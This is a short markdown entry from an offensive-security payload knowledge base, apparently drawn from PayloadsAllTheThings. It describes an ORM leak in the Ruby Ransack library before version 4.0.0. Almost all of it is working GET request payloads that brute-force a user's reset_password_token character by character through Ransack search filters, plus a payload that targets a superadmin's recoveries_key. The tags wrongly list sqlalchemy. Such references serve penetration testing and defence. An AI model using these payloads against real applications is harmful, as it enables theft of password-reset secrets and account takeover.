---
id: patt-orm-leak-ransack-ruby
name: ORM Leak — Ransack (Ruby)
description: Only in Ransack < `4.0.0`.
tags: [web, payloadsallthethings, orm, orm-leak, sqlalchemy]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:ORM Leak/README.md
---

## Ransack (Ruby)

Only in Ransack < `4.0.0`.


* Extracting the `reset_password_token` field of a user

    ```ps1
    GET /posts?q[user_reset_password_token_start]=0 -> Empty results page
    GET /posts?q[user_reset_password_token_start]=1 -> Empty results page
    GET /posts?q[user_reset_password_token_start]=2 -> Results in page

    GET /posts?q[user_reset_password_token_start]=2c -> Empty results page
    GET /posts?q[user_reset_password_token_start]=2f -> Results in page
    ```

* Target a specific user and extract his `recoveries_key`

    ```ps1
    GET /labs?q[creator_roles_name_cont]=​superadmin​​&q[creator_recoveries_key_start]=0
    ```
